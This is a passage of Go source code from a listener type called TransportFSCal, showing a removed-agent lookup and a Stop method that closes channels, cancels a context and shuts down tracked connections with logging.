	logInfo("markRemovedAgent: persisted removed agent tombstone for %s", agentID)
}

func (t *TransportFSCal) isRemovedAgent(agentID string) bool {
	t.mu.RLock()
	removed := t.removedAgents[agentID]
	t.mu.RUnlock()
	return removed
}

// ==================== Stop ====================

func (t *TransportFSCal) Stop() error {
	if !t.Active {
		logWarn("Stop: listener '%s' is already inactive", t.Name)
		return nil
	}

	logInfo("========== Stopping listener '%s' ==========", t.Name)
	logInfo("Stop: active connections: %d, known agents: %d", len(t.connections), len(t.knownAgentIDs))

	t.Active = false

	select {
	case <-t.stopChan:
	default:
		close(t.stopChan)
	}

	if t.cancel != nil {
		t.cancel()
	}

	t.mu.Lock()
	conns := make([]*ConnectionState, 0, len(t.connections))
	for _, conn := range t.connections {
		conns = append(conns, conn)
	}
	t.mu.Unlock()

	logInfo("Stop: closing %d active connections...", len(conns))
	for _, conn := range conns {
		t.closeConnection(conn)
	}

	t.wg.Wait()
	logInfo("Stop: listener '%s' stopped successfully", t.Name)
	return nil
}
